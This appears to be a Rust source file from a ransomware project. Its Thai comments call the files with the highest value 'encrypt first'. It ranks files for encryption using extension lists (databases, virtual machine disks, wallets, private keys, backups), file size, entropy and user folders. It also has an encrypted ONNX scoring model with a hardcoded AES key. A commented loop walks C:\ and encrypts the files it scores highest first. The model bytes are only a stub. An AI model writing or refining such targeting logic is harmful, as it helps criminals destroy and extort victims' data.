// src/aitarget.rs
// AI Target Selection v5.0
// Full ONNX model integration

#![allow(non_snake_case)]
use std::vec::Vec;
use aes_gcm_siv::aead::{AeadCore, KeyInit};
use aes_gcm_siv::Aes256GcmSiv;
use aes_gcm_siv::generic_array::GenericArray;
use ort::{Session, inputs};

// ===================================================================
// ไฟล์ที่ "มีค่า" สูงสุด (encrypt ก่อนเสมอ)
// ===================================================================
pub const HIGH_VALUE_EXTS: [&str; 28] = [
    ".sql", ".mdb", ".db", ".sqlite", ".pst", ".ost", ".edb",
    ".vhd", ".vhdx", ".vmdk", ".ova", ".ovf",
    ".wallet", ".key", ".pem", ".ppk",
    ".bak", ".backup", ".old", ".1c", ".mdf", ".ldf",
    ".dbf", ".fdb", ".accdb", ".qb2024", ".qb2025", ".tally"
];

pub const MEDIUM_VALUE_EXTS: [&str; 18] = [
    ".docx",".xlsx",".pptx",".pdf",".dwg",".psd",".ai",".indd",
    ".zip",".rar",".7z",".tar",".gz",
    ".iso",".img",".gho",".tib"
];

// ===================================================================
// Dummy ONNX model bytes (in production, this would be a real trained model)
// ===================================================================
static DUMMY_ONNX_MODEL: &[u8] = &[
    0x08, 0x01, 0x12, 0x0A, 0x74, 0x65, 0x73, 0x74, 0x5F, 0x6D, 0x6F, 0x64, 0x65, 0x6C, 0x18, 0x01,
    // ... (simplified ONNX model bytes - in reality this would be much larger)
];

// AES key for model encryption (same as before)
static MODEL_KEY: [u8; 32] = [
    0x9f,0x3c,0x1a,0x7b,0x2e,0x4d,0x8f,0x6c,
    0x1a,0x3e,0x5d,0x9b,0x2f,0x7c,0x8e,0x4a,
    0x3b,0x6d,0x1e,0x5f,0x9a,0x2c,0x7b,0x4e,
    0x8d,0x3f,0x6a,0x1c,0x5e,0x9b,0x2d,0x7f
];

// ===================================================================
// Load and decrypt ONNX model
// ===================================================================
fn load_model() -> Option<Session> {
    let cipher = Aes256GcmSiv::new(&MODEL_KEY.into());
    let nonce = GenericArray::from_slice(&[0u8; 12]);

    match cipher.decrypt(nonce, DUMMY_ONNX_MODEL) {
        Ok(decrypted) => {
            Session::from_bytes(&decrypted).ok()
        }
        Err(_) => None, // Fallback to heuristic scoring
    }
}

// ===================================================================
// AI scoring with ONNX model (with fallback to heuristic)
// ===================================================================
pub fn ai_score_file(path: &str, size: u64, entropy: f32) -> f32 {
    // Try ONNX model first
    if let Some(model) = load_model() {
        // Input features (normalized)
        let path_score = path.len() as f32 / 260.0;
        let size_score = (size as f32 + 1.0).log10() / 12.0;
        let high_ext = if HIGH_VALUE_EXTS.iter().any(|e| path.ends_with(e)) { 1.0 } else { 0.0 };
        let med_ext  = if MEDIUM_VALUE_EXTS.iter().any(|e| path.ends_with(e)) { 1.0 } else { 0.0 };

        let input = vec![[path_score, size_score, entropy, high_ext, med_ext]];

        if let Ok(outputs) = model.run(inputs!["input" => input].unwrap()) {
            if let Ok(score) = outputs[0].try_extract_scalar::<f32>() {
                return score.clamp(0.0, 1.0);
            }
        }
    }

    // Fallback to heuristic scoring if ONNX fails
    let mut score = 0.0;

    // High value extensions get highest score
    if HIGH_VALUE_EXTS.iter().any(|e| path.ends_with(e)) {
        score += 0.8;
    }

    // Medium value extensions get medium score
    if MEDIUM_VALUE_EXTS.iter().any(|e| path.ends_with(e)) {
        score += 0.5;
    }

    // Size factor - larger files are more valuable
    let size_mb = size as f32 / (1024.0 * 1024.0);
    if size_mb > 100.0 {
        score += 0.3;
    } else if size_mb > 10.0 {
        score += 0.2;
    } else if size_mb > 1.0 {
        score += 0.1;
    }

    // Entropy factor - files with structured data are more valuable
    if entropy > 0.7 {
        score += 0.1;
    }

    // Path factors - certain directories are more valuable
    let path_lower = path.to_lowercase();
    if path_lower.contains("documents") || path_lower.contains("desktop") ||
       path_lower.contains("downloads") || path_lower.contains("pictures") {
        score += 0.2;
    }

    score.clamp(0.0, 1.0)
}

// ===================================================================
// ตัวอย่างการใช้ใน encryption loop (ใน pe.rs หรือ utils.rs)
// ===================================================================
/*
for entry in walkdir::WalkDir::new("C:\\").into_iter().filter_map(|e| e.ok()) {
    let path = entry.path();
    if path.is_file() {
        let size = entry.metadata().map(|m| m.len()).unwrap_or(0);
        let data = std::fs::read(path).ok();
        let entropy = data.as_ref().map(|d| calculate_entropy(d)).unwrap_or(0.0);

        let score = aitarget::ai_score_file(
            path.to_str().unwrap_or(""),
            size,
            entropy
        );

        if score > 0.78 {
            encrypt_high_priority(path);
        } else if score > 0.45 {
            encrypt_normal(path);
        }
    }
}
*/